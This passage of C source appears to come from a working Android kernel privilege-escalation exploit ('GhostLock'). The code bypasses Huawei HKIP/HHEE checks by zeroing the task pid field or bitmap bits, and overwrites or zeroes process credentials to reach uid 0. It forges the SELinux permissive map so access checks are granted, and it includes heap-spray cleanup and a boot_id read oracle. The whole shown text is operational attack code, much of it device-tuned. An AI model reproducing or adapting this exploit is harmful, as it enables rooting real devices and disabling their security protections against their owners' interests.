                    int bf = open("/proc/sys/kernel/random/boot_id",
                                  O_RDONLY | O_CLOEXEC);
                    if (bf >= 0) {
                        ssize_t bn = read(bf, pa, sizeof(pa) - 1);
                        close(bf);
                        if (bn > 0)
                            pa[bn] = 0;
                    }
                }
                printf("[gl] HKIP-PID0-COLLAT zero8 rc=%d AFTER=%s "
                       "(want 00000000...)\n", rp, pa);
                printf("[gl] HKIP-PID0-VERIFY: pid bytes %.8s rc=%d -> %s\n",
                       pa, rp,
                       (rp == 0 && strncmp(pa, "00000000", 8) == 0)
                           ? "PASS" : "FAIL");
                fflush(stdout);
                if (rp != 0 || strncmp(pa, "00000000", 8) != 0) {
                    rp = rg = -1;
                    printf("[gl] HKIP-PID0-COLLAT: zero write not confirmed "
                           "-> refusing cred swap and parking\n");
                    fflush(stdout);
                    gl_park_safe(hwfd, "hkip-after-fail");
                }
#endif
            }
#elif defined(GL_HKIP_PID_ZERO_DIRECTMAP)
            /* One write, no byte-write backend needed.
             *
             * The rb_erase primitive stores its 8-byte *value* at the target.
             * Aiming it at the HKIP index field therefore needs a value whose
             * low 32 bits are zero; `mm & ~0xffffffff` is a 4 GiB-aligned
             * direct-map address (the leaked mm is a linear-map address), so it
             * is canonical and dereferenceable, and the store leaves
             * *(u32 *)(task+GL_TASK_HKIP_INDEX_OFF) == 0 -> hkip allows us.
             * Cost: the neighbouring tgid half gets the pointer's high 32 bits
             * (garbage tgid: getpid()/proc visibility affected, syscalls and
             * file writes not). */
            int rp = -1, rg = -1;
            {
                uint64_t v = g_gl_mm_b & ~0xffffffffull;
                uint64_t idx = task + GL_TASK_HKIP_INDEX_OFF;
                rp = gl_write(s1_pair(GL_PAIR_HKIP_UID), g_gl_page.task, idx, v,
                              hwfd, 1);
                rg = rp;
                printf("[gl] hkip dmz: task+%#x (%#llx) <- %#llx (pid=0,"
                       " tgid=%#x) rc=%d\n",
                       (unsigned)GL_TASK_HKIP_INDEX_OFF,
                       (unsigned long long)idx, (unsigned long long)v,
                       (unsigned)(v >> 32), rp);
                fflush(stdout);
            }
#elif defined(GL_HKIP_PID_ZERO)
            int rp = -1, rg = -1;
            {
                uint64_t idx = task + GL_TASK_HKIP_INDEX_OFF;
                /* M2 (review): HKIP does NOT read the pid through the pid
                 * namespace.  hkip_check_uid_root() loads task_struct.pid
                 * directly (Image-hma: ldrsw x8,[x19,#1528] = 0x5f8), whereas
                 * getpid()/proc use task_tgid_vnr()/pid_nr_ns() and read
                 * task->tgid plus the namespace map -- so "/proc/self/stat Pid"
                 * can never show 0 for a cleared task->pid, and that fd even
                 * belonged to a different task.  The only honest readback is the
                 * boot_id oracle we already own: point random_table[5].data at
                 * task+0x5f8 and read the 16 bytes back through
                 * /proc/sys/kernel/random/boot_id, before and after the byte
                 * write.  Before: the first 4 bytes are the live pid (string
                 * starts with its hex bytes).  After: they must be 00000000. */
                char pb[64], pa[64];
                int prc = gl_write(s1_pair(GL_PAIR_ORACLE), g_gl_page.task,
                                   g_gl_random_table + GL_BOOTID_SLOT, idx,
                                   hwfd, 1);
                pb[0] = pa[0] = 0;
                {
                    int bf = open("/proc/sys/kernel/random/boot_id",
                                  O_RDONLY | O_CLOEXEC);
                    if (bf >= 0) {
                        ssize_t bn = read(bf, pb, sizeof(pb) - 1);
                        close(bf);
                        if (bn > 0) { pb[bn] = 0; }
                    }
                }
                printf("[gl] hkip pid0: task+%#x (%#llx) <- 0 via byte-write; "
                       "oracle rc=%d\n", (unsigned)GL_TASK_HKIP_INDEX_OFF,
                       (unsigned long long)idx, prc);
                printf("[gl] HKIP-PID0 readback BEFORE: boot_id=%s", pb);
                fflush(stdout);
                rp = gl_bytezero(idx, 0);
                rg = rp;   /* the same field feeds the uid and gid checks */
                {
                    int bf = open("/proc/sys/kernel/random/boot_id",
                                  O_RDONLY | O_CLOEXEC);
                    if (bf >= 0) {
                        ssize_t bn = read(bf, pa, sizeof(pa) - 1);
                        close(bf);
                        if (bn > 0) { pa[bn] = 0; }
                    }
                }
                printf("[gl] HKIP-PID0 readback AFTER:  boot_id=%s", pa);
                printf("[gl] HKIP-PID0-VERIFY: byte-write rc=%d, pid bytes %s "
                       "(want 00000000) -> %s\n", rp, pa,
                       (rp == 0 && strncmp(pa, "00000000", 8) == 0)
                           ? "PASS" : "FAIL");
                fflush(stdout);
                if (rp != 0) {
                    printf("[gl] HKIP-BYPASS-UNAVAILABLE: refusing the credential "
                           "swap (a bitmap write would fault under HHEE)\n");
                    fflush(stdout);
                    gl_park_safe(hwfd, "hkip-unavailable");
                }
            }
#else
            /* Default: bitmap writes (QEMU rehearsal; HHEE is off there, on the
             * device those pages are read-only and monitored -- see the comment
             * above).  Device targets must define GL_HKIP_PID_ZERO. */
            int rp = -1, rg = -1;
            {
                uint64_t bits = 0;
                if (gl_sym_slide("hkip_uid_root_bits",
                                 GL_LINK_HKIP_UID_ROOT_BITS, &bits) == 0 &&
                    g_gl_zero) {
                    long pid = (long)g_gl_pid_b;
                    long byte = pid / 8;
                    if (byte >= 5) {
                        rp = gl_write(s1_pair(GL_PAIR_HKIP_UID), g_gl_page.task,
                                      bits + (uint64_t)(byte - 5), g_gl_zero,
                                      hwfd, 1);
                        printf("[gl] hkip bit: bits=%#llx pid=%ld write@%#llx rc=%d\n",
                               (unsigned long long)bits, pid,
                               (unsigned long long)(bits + byte - 5), rp);
                    } else {
                        printf("[gl] hkip bit: pid %ld too small\n", pid);
                    }
                } else {
                    printf("[gl] hkip bit: symbol not found\n");
                }
                fflush(stdout);
            }
            /* Same for the GID half: hkip_check_xid_root() calls
             * hkip_check_gid_root() as well, and init_cred has gid 0.
             * Measured on gl-cred-r33: the uid bit alone produced
             * "GID root escalation!" and the task was killed again. */
            {
                uint64_t gbits = 0;
                if (gl_sym_slide("hkip_gid_root_bits",
                                 GL_LINK_HKIP_GID_ROOT_BITS, &gbits) == 0 &&
                    g_gl_zero) {
                    long pid = (long)g_gl_pid_b;
                    long byte = pid / 8;
                    if (byte >= 5) {
                        rg = gl_write(s1_pair(GL_PAIR_HKIP_GID), g_gl_page.task,
                                      gbits + (uint64_t)(byte - 5), g_gl_zero,
                                      hwfd, 1);
                        printf("[gl] hkip gid bit: bits=%#llx rc=%d\n",
                               (unsigned long long)gbits, rg);
                    }
                } else {
                    printf("[gl] hkip gid bit: symbol not found\n");
                }
                fflush(stdout);
            }
#endif
#ifdef GL_CHAIN_ROUTE_A
            /* Route A: keep B's shell-SID cred and zero uid/gid/suid/sgid/
             * euid/egid/fsuid in place (fsgid stays 2000).  init_cred is not
             * touched at all. */
            int r2 = -1, r3 = -1, r4 = -1;
            uint64_t cred = 0;
            {
                uint64_t ol = s1_pair(GL_PAIR_HKIP_GID); /* pair 2 */
                if (!ol) {
                    printf("[route-a] pair allocation failed -> parking\n");
                    fflush(stdout);
                    gl_park_safe(hwfd, "route-a-pair");
                }
                int orc = gl_write(ol, g_gl_page.task,
                                   g_gl_random_table + GL_BOOTID_SLOT,
                                   task + GL_OFF_CRED, hwfd, 1);
                char cb[64];
                cb[0] = 0;
                {
                    int bf = open("/proc/sys/kernel/random/boot_id",
                                  O_RDONLY | O_CLOEXEC);
                    if (bf >= 0) {
                        ssize_t bn = read(bf, cb, sizeof(cb) - 1);
                        close(bf);
                        if (bn > 0)
                            cb[bn] = 0;
                    }
                }
                int cok = (orc == 0 && bootid_first_qword(&cred) == 0);
                for (size_t ci = 0; ci < strlen(cb); ci++)
                    if (cb[ci] == '\n' || cb[ci] == '\r')
                        cb[ci] = 0;
                printf("[route-a] oracle task->cred rc=%d boot_id=%s "
                       "cred=%#llx\n", orc, cb, (unsigned long long)cred);
                fflush(stdout);
                if (!cok || cred < 0xffff000000000000ull || (cred & 7u) != 0 ||
                    cred == task || cred == mm_b) {
                    printf("[route-a] bad cred pointer %#llx -> parking\n",
                           (unsigned long long)cred);
                    fflush(stdout);
                    gl_park_safe(hwfd, "route-a-bad-cred");
                }
                /* zero 8 bytes at each target; keep fsgid (cred+32) = 2000 */
                r2 = gl_write_zero8(s1_pair(GL_PAIR_WRITE2), g_gl_page.task,
                                    cred + 4, hwfd, 1);   /* uid, gid */
                r3 = gl_write_zero8(s1_pair(GL_PAIR_WRITE3), g_gl_page.task,
                                    cred + 16, hwfd, 1);  /* sgid, euid */
                r4 = gl_write_zero8(s1_pair(GL_PAIR_BYTEZERO), g_gl_page.task,
                                    cred + 24, hwfd, 1);  /* egid, fsuid */
                printf("[route-a] cred zero8 uid+gid=%d sgid+euid=%d "
                       "egid+fsuid=%d (cred=%#llx)\n", r2, r3, r4,
                       (unsigned long long)cred);
                fflush(stdout);
                if (r2 != 0 || r3 != 0 || r4 != 0) {
                    printf("[route-a] zero writes failed -> parking\n");
                    fflush(stdout);
                    gl_park_safe(hwfd, "route-a-zero-fail");
                }
            }
            printf("[gl] RESULT: uid=%d euid=%d (route A: B cred zeroed, "
                   "SID kept)\n", (int)getuid(), (int)geteuid());
            if (rp == 0 && rg == 0 && r2 == 0 && r3 == 0 && r4 == 0 &&
                g_gl_pid_b > 0) {
#else
            int r2 = gl_write(s1_pair(GL_PAIR_WRITE2), g_gl_page.task,
                              task + GL_OFF_REAL_CRED, g_gl_init_cred, hwfd, 1);
            int r3 = gl_write(s1_pair(GL_PAIR_WRITE3), g_gl_page.task,
                              task + GL_OFF_CRED, g_gl_init_cred, hwfd, 1);
            printf("[gl] write2/3 rc=%d/%d\n", r2, r3);
            fflush(stdout);
            printf("[gl] RESULT: uid=%d euid=%d\n", (int)getuid(),
                   (int)geteuid());
            if (rp == 0 && rg == 0 && r2 == 0 && r3 == 0 && g_gl_pid_b > 0) {
#endif
                if (g_gl_sh2)
                    __atomic_store_n(&g_gl_sh2->state, 2, __ATOMIC_RELEASE);
                /* Wait for the child to actually create the file.  A fixed
                 * sleep is not enough: the parent's exit delivers the child's
                 * PR_SET_PDEATHSIG, and killing it in the middle of open()
                 * was exactly what gl-cred-r28/r29 showed -- MARK_UID0 printed
                 * from uid 0, but no "[proof] open ..." line ever appeared. */
                {
                    int marker_printed = 0;
                    for (int w = 0; w < 100; w++) {
                        if (!marker_printed && g_gl_sh2 &&
                            __atomic_load_n(&g_gl_sh2->kernel_proof_stage,
                                            __ATOMIC_ACQUIRE) == 1) {
                            int puid = __atomic_load_n(
                                &g_gl_sh2->kernel_proof_uid,
                                __ATOMIC_RELAXED);
                            int peuid = __atomic_load_n(
                                &g_gl_sh2->kernel_proof_euid,
                                __ATOMIC_RELAXED);
                            int gfd = __atomic_load_n(
                                &g_gl_sh2->kernel_proof_gate_fd,
                                __ATOMIC_RELAXED);
                            int ge = __atomic_load_n(
                                &g_gl_sh2->kernel_proof_gate_errno,
                                __ATOMIC_RELAXED);
                            printf("[gl] B_PROOF_MARKER stage=1 uid=%d "
                                   "euid=%d gate_fd=%d gate_errno=%d "
                                   "(parent shell-SID view)\n",
                                   puid, peuid, gfd, ge);
                            fflush(stdout);
                            marker_printed = 1;
                        }
                        if (access("/tmp/proof-uid0.txt", R_OK) == 0 ||
                            access("/proof-uid0.txt", R_OK) == 0 ||
                            access("/data/local/tmp/proof-uid0.txt", R_OK) == 0)
                            break;
                        usleep(100000);
                    }
                    if (!marker_printed && g_gl_sh2 &&
                        __atomic_load_n(&g_gl_sh2->kernel_proof_stage,
                                        __ATOMIC_ACQUIRE) == 1) {
                        int puid = __atomic_load_n(
                            &g_gl_sh2->kernel_proof_uid,
                            __ATOMIC_RELAXED);
                        int peuid = __atomic_load_n(
                            &g_gl_sh2->kernel_proof_euid,
                            __ATOMIC_RELAXED);
                        int gfd = __atomic_load_n(
                            &g_gl_sh2->kernel_proof_gate_fd,
                            __ATOMIC_RELAXED);
                        int ge = __atomic_load_n(
                            &g_gl_sh2->kernel_proof_gate_errno,
                            __ATOMIC_RELAXED);
                        printf("[gl] B_PROOF_MARKER stage=1 uid=%d euid=%d "
                               "gate_fd=%d gate_errno=%d (parent shell-SID "
                               "view)\n", puid, peuid, gfd, ge);
                        fflush(stdout);
                        marker_printed = 1;
                    }
                    if (!marker_printed) {
                        printf("[gl] B_PROOF_MARKER stage=0 "
                               "(10s timeout: B did not reach the post-gate "
                               "marker; gate unverified)\n");
                        fflush(stdout);
                    }
                }
                int pf = open("/proof-uid0.txt", O_RDONLY | O_CLOEXEC);
                if (pf < 0)
                    pf = open("/tmp/proof-uid0.txt", O_RDONLY | O_CLOEXEC);
                if (pf < 0)
                    pf = open("/data/local/tmp/proof-uid0.txt",
                              O_RDONLY | O_CLOEXEC);
                if (pf >= 0) {
                    char pb[256];
                    ssize_t pn = read(pf, pb, sizeof(pb) - 1);
                    close(pf);
                    if (pn > 0) {
                        pb[pn] = '\0';
                        printf("[gl] PROOF: %s", pb);
                        fflush(stdout);
                    }
                } else {
                    printf("[gl] proof file not found (errno=%d)\n", errno);
                    fflush(stdout);
                }
            }
#ifdef GL_HKIP_PID_ZERO_COLLAT
            else {
                printf("[gl] CHAIN-FAIL: pid-zero/cred writes not all "
                       "confirmed (rp=%d rg=%d r2=%d r3=%d) -> parking "
                       "(no exit, no kill of B)\n", rp, rg, r2, r3);
                fflush(stdout);
                gl_park_safe(hwfd, "chain-fail");
            }
#endif
            /* The escalated task is the parked child, not us, so read its
             * creds back through /proc -- that is the world-readable proof. */
            if (g_gl_pid_b > 0) {
                char path[64], buf[4096];
                int f = -1;
                snprintf(path, sizeof(path), "/proc/%d/status",
                         g_gl_pid_b);
                f = open(path, O_RDONLY | O_CLOEXEC);
                if (f >= 0) {
                    ssize_t rn = read(f, buf, sizeof(buf) - 1);
                    close(f);
                    if (rn > 0) {
                        buf[rn] = '\0';
#ifdef GL_CHAIN_ROUTE_A
                        static const char *keys[] = {
                            "Uid:", "Gid:", "CapInh:", "CapPrm:",
                            "CapEff:", "CapBnd:"
                        };
                        for (unsigned ki = 0;
                             ki < sizeof(keys) / sizeof(keys[0]); ki++) {
                            char *p = strstr(buf, keys[ki]);
                            if (p) {
                                char *nl = strchr(p, '\n');
                                int len = nl ? (int)(nl - p + 1)
                                             : (int)strlen(p);
                                printf("[gl] child status: %.*s", len, p);
                            }
                        }
#else
                        char *u = strstr(buf, "Uid:");
                        char *c = strstr(buf, "CapEff:");
                        printf("[gl] child status: %s", u ? u : "(no Uid:)");
                        if (c)
                            printf("[gl] child status: %s", c);
#endif
                    }
                }
                fflush(stdout);
            }
#ifdef GL_CHAIN_ROUTE_A_PERMISSIVE
            /* A2: forge policydb.permissive_map so every AVC decision whose
             * source type falls in the forged node's window is granted
             * (avc_denied() honours avd->flags & AVD_FLAGS_PERMISSIVE).
             * W1 publishes the node, W2 raises highbit; in between highbit is
             * still 0, so ebitmap_get_bit() returns 0 early and no reader can
             * observe a half-built node.  Runs only on the fully successful
             * Route A chain, before the bootid-restore cleanup and the park. */
#ifndef GL_LINK_POLICYDB
#error "GL_CHAIN_ROUTE_A_PERMISSIVE needs -DGL_LINK_POLICYDB=<policydb link address>"
#endif
            {
                uint64_t pdb = GL_LINK_POLICYDB + g_cap_slide;
                if (!g_cap_slide || (g_cap_slide & 0x1fffffull) ||
                    pdb < 0xffff000000000000ull) {
                    printf("[route-a-perm] unusable slide %#llx -> parking\n",
                           (unsigned long long)g_cap_slide);
                    fflush(stdout);
                    gl_park_safe(hwfd, "route-a-perm-slide");
                }
                /* highbit must be >= the top type of the window; if the
                 * captured S page ever had a tiny low32 this would silently
                 * narrow the effect, so say so in the log. */
                uint32_t hb = (uint32_t)(g_gl_page.base + GL_PERM_VALUE_OFF);
                if (hb < (uint32_t)(GL_PERM_STARTBIT + 128))
                    printf("[route-a-perm] WARN highbit low32=%u < window top %u "
                           "(permissive effect would be partial)\n",
                           (unsigned)hb, (unsigned)(GL_PERM_STARTBIT + 128));
                /* Per-write begin markers: the walk's own lines carry no
                 * target/value, and the host capture can lose the last line,
                 * so a merged-run panic would otherwise be unattributable. */
                printf("[route-a-perm] W1 begin target=%#llx value=%#llx\n",
                       (unsigned long long)(pdb + 0x1c8),
                       (unsigned long long)(g_gl_page.base + GL_PERM_NODE_OFF));
                fflush(stdout);
                int w1 = gl_write(s1_pair(GL_PAIR_REDIRECT0), g_gl_page.task,
                                  pdb + 0x1c8,
                                  g_gl_page.base + GL_PERM_NODE_OFF,
                                  hwfd, 1);
                printf("[route-a-perm] W2 begin target=%#llx value=%#llx\n",
                       (unsigned long long)(pdb + 0x1d0),
                       (unsigned long long)(g_gl_page.base + GL_PERM_VALUE_OFF));
                fflush(stdout);
                int w2 = gl_write(s1_pair(GL_PAIR_REDIRECT1), g_gl_page.task,
                                  pdb + 0x1d0,
                                  g_gl_page.base + GL_PERM_VALUE_OFF,
                                  hwfd, 1);
                printf("[route-a-perm] pdb=%#llx node=%#llx value=%#llx "
                       "startbit=%u maps1=%#llx W1=%d W2=%d\n",
                       (unsigned long long)pdb,
                       (unsigned long long)(g_gl_page.base + GL_PERM_NODE_OFF),
                       (unsigned long long)(g_gl_page.base + GL_PERM_VALUE_OFF),
                       (unsigned)GL_PERM_STARTBIT,
                       (unsigned long long)GL_PERM_MAPS1, w1, w2);
                fflush(stdout);
                if (w1 != 0 || w2 != 0) {
                    printf("[route-a-perm] write failed -> parking\n");
                    fflush(stdout);
                    gl_park_safe(hwfd, "route-a-perm-fail");
                }
            }
#endif
#if defined(GL_DEVICE_CLEANUP)
            /* G5: random_table[5].data now points at the live child's mm; put
             * it back before anything reads boot_id again, then reboot.  A
             * second success in the same boot is forbidden: the second
             * put_cred(init_cred) would free a static object. */
            {
                /* C4: sysctl_bootid is a 16-byte static array, so using it as
                 * the stored value lets the rb_erase collateral write land at
                 * +0x10 and cross the array boundary.  Point the sysctl at a
                 * 0x2000-byte object we own instead (boot_id then reads those
                 * bytes, which is harmless), and require a captured slide --
                 * without it random_table itself is not relocated. */
                gl_park_safe(hwfd, "bootid-restore");
            }
#endif
        } else {
            printf("[gl] write1 failed or owner unreadable\n");
            /* If write1 landed but the owner could not be decoded, the oracle
             * already points into the child's mm; restore it before parking. */
            if (wok == 0)
                gl_park_safe(hwfd, "owner-unreadable");
#ifdef GL_HKIP_PID_ZERO_COLLAT
            else {
                /* The live child B is already hardened (PDEATHSIG=0), so the
                 * parent must not exit and orphan it.  Park instead. */
                printf("[gl] write1 failed before the walk (wok=%d) -> "
                       "parking (B stays alive, no cred writes)\n", wok);
                fflush(stdout);
                for (;;)
                    pause();
            }
#endif
        }
        fflush(stdout);
    }
#elif defined(GL_CHAIN_ORACLE)
    /* One pointer write, no function pointer anywhere: point the boot_id
     * sysctl at the always-zero page.  If the read oracle works, boot_id then
     * reads 16 zero bytes and prints 00000000-0000-...0. */
    if (hwfd >= 0 && g_gl_random_table && g_gl_zero)
        wok = gl_write(g_gl_page.lock, g_gl_page.task,
                       g_gl_random_table + GL_BOOTID_SLOT, g_gl_zero, hwfd, 1);
#elif !defined(GL_CHAIN_PROBE)
    if (hwfd >= 0)
        wok = gl_write(g_gl_page.lock, g_gl_page.task,
                       g_gl_ashmem_misc + 0x10 /* miscdevice.fops */,
                       g_gl_page.fops, hwfd, 1);
#endif
    printf("[gl] write stage rc=%d\n", wok);
    fflush(stdout);

#if defined(GL_CHAIN_ORACLE) && !defined(GL_CHAIN_CRED)
    gl_dump_bootid("after");
    printf("[gl] RESULT: oracle mode, escalation skipped\n");
    fflush(stdout);
    sleep(5);
    (void)target_page;
#endif

    int esc = -1;
    /* H11 (review): in a GL_CHAIN_CRED build the credential chain *is* the
     * escalation; gl_escalate() would fork a SIGSEGV helper on top of it. */
#if !defined(GL_CHAIN_CRED) && !defined(GL_CHAIN_ORACLE)
    if (wok == 0)
        esc = gl_escalate(g_gl_core_pattern, g_gl_gadget, "/tmp/h", 1);
#endif
    printf("[gl] escalate rc=%d\n", esc);
    fflush(stdout);
    if (wok == 0 && esc == 0)
        printf("[gl] RESULT: uid 2000 -> uid 0 via GhostLock + core_pattern\n");

    /* The kpageflags-based verdict was removed: KPF_SLAB is always 0 on this
     * kernel, so it cannot distinguish "reclaimed by our spray" from "taken by
     * an unrelated mm_struct".  Page contents (the marker) are the real
     * witness and are checked from outside the guest. */
    printf("[reclaim] mm slabs %ld -> %ld -> %ld; dma slabs %ld -> %ld -> %ld; prefill=%d burst=%d\n",
           mm_before_free, mm_mid_free, mm_after_free,
           dma_before, dma_prefilled, dma_after_burst,
           prefill_sends, burst_sends);
    g_reclaim_mm = shared->mm;
    g_reclaim_page_va = target_page;
    g_reclaim_page_struct = page_struct_for(target_page);
    g_reclaim_marker = *(uint64_t *)aligned_payload;
    g_reclaim_hold = 1;
    printf("RECLAIM_HOLD mm=%#llx page=%#llx marker=%#llx objects=8\n",
           (unsigned long long)shared->mm,
           (unsigned long long)target_page,
           (unsigned long long)*(uint64_t *)payload);
    printf("[probe] pausing %d seconds for host-side GDB inspection\n",
           POST_FREE_HOLD_SECONDS);
    sleep(POST_FREE_HOLD_SECONDS);

    /* Teardown after the verification window.  The seed processes have been
     * kept alive on purpose (they hold the node partial list up); reap them now
     * that the reclaim has been observed. */
    close_process_fds(held, held_count - 1);
    close_process_fds(post, objects_per_slab);
    close_process_fds(seeds, SEED_SLABS * objects_per_slab);
    kill_processes(post, objects_per_slab);
    kill_processes(seeds, SEED_SLABS * objects_per_slab);
    close_process_fds(held + held_count - 1, 1);
    close(boundary.mem_fd);
    close_all_sockets();
    free(payload);
    free(seeds);
    free(post);
    free(pre);
    free(held);
    munmap(shared, PAGE_SIZE_BYTES);
    return burst_sends == SPRAY_SOCKS ? 0 : 1;

fail_after_burst:
    if (gate_a_wr >= 0) {
        close(gate_a_wr);
        gate_a_wr = -1;
    }
    if (gate_b_wr >= 0) {
        close(gate_b_wr);
        gate_b_wr = -1;
    }
    for (int gi = 0; gi < 4; gi++) {
        if (g_gate_fd[gi] >= 3)
            close(g_gate_fd[gi]);
        g_gate_fd[gi] = -1;
    }
    if (b_proc.pid > 0) {
        kill(b_proc.pid, SIGKILL);
        waitpid(b_proc.pid, NULL, 0);
        b_proc.pid = -1;
    }
    if (b_proc.mem_fd >= 0) {
        close(b_proc.mem_fd);
        b_proc.mem_fd = -1;
    }
    if (leak.pid > 0) {
        kill(leak.pid, SIGKILL);
        waitpid(leak.pid, NULL, 0);
        leak.pid = -1;
    }
    if (leak.mem_fd >= 0) {
        close(leak.mem_fd);
        leak.mem_fd = -1;
    }
    if (held && held_count < MAX_HELD_PROCESSES && held[held_count].pid > 0) {
        kill(held[held_count].pid, SIGKILL);
        waitpid(held[held_count].pid, NULL, 0);
        held[held_count].pid = -1;
        if (held[held_count].mem_fd >= 0) {
            close(held[held_count].mem_fd);
            held[held_count].mem_fd = -1;
        }
    }
    if (pre) {
        kill_processes(pre, pre_count);
        close_process_fds(pre, pre_count);
    }
    if (post) {
        kill_processes(post, objects_per_slab);
        close_process_fds(post, objects_per_slab);
    }
    if (seeds) {
        kill_processes(seeds, SEED_SLABS * objects_per_slab);
        close_process_fds(seeds, SEED_SLABS * objects_per_slab);
    }
    if (sh2) {
        munmap(sh2, PAGE_SIZE_BYTES);
        sh2 = NULL;
        g_gl_sh2 = NULL;
    }
    if (shared && shared != MAP_FAILED)
        munmap(shared, PAGE_SIZE_BYTES);
    free(payload);
    free(seeds);
    free(post);
    free(pre);
    free(held);
    close_all_sockets();
    return r9_retry_code(1);

fail_with_leak:
    /* held_count is 0 when the leak itself failed, and passing (size_t)-1 to
     * kill_processes() walks a huge array -- that is the SIGSEGV seen on the
     * device after "KernelSnitch failed" (work/logs/dev-probe-r1.log). */
    kill_processes(held, held_count > 0 ? held_count - 1 : 0);
    if (leak.pid > 0) {
        kill(leak.pid, SIGKILL);
        waitpid(leak.pid, NULL, 0);
    }
    close(leak.mem_fd);
fail_grooming:
    if (pre) {
        kill_processes(pre, pre_count);
        close_process_fds(pre, pre_count);
    }
    if (post) {
        kill_processes(post, objects_per_slab);
        close_process_fds(post, objects_per_slab);
    }
    if (seeds) {
        kill_processes(seeds, SEED_SLABS * objects_per_slab);
        close_process_fds(seeds, SEED_SLABS * objects_per_slab);
    }
    if (shared != MAP_FAILED)
        munmap(shared, PAGE_SIZE_BYTES);
    free(payload);
fail_before_leak:
    kill_processes(held, held_count);
    close_process_fds(held, held_count);
    if (boundary.pid > 0) {
        kill(boundary.pid, SIGKILL);
        waitpid(boundary.pid, NULL, 0);
    }
    if (boundary.mem_fd >= 0)
        close(boundary.mem_fd);
    close_all_sockets();
    free(held);
    return r9_retry_code(1);

fail_after_leak:
    close(leak.mem_fd);
    close_process_fds(held, held_count - 1);
    close_process_fds(post, objects_per_slab);
    close_process_fds(seeds, SEED_SLABS * objects_per_slab);
    close_all_sockets();
    free(payload);
    free(seeds);
    free(post);
    free(pre);
    free(held);
    munmap(shared, PAGE_SIZE_BYTES);
    return r9_retry_code(1);
}
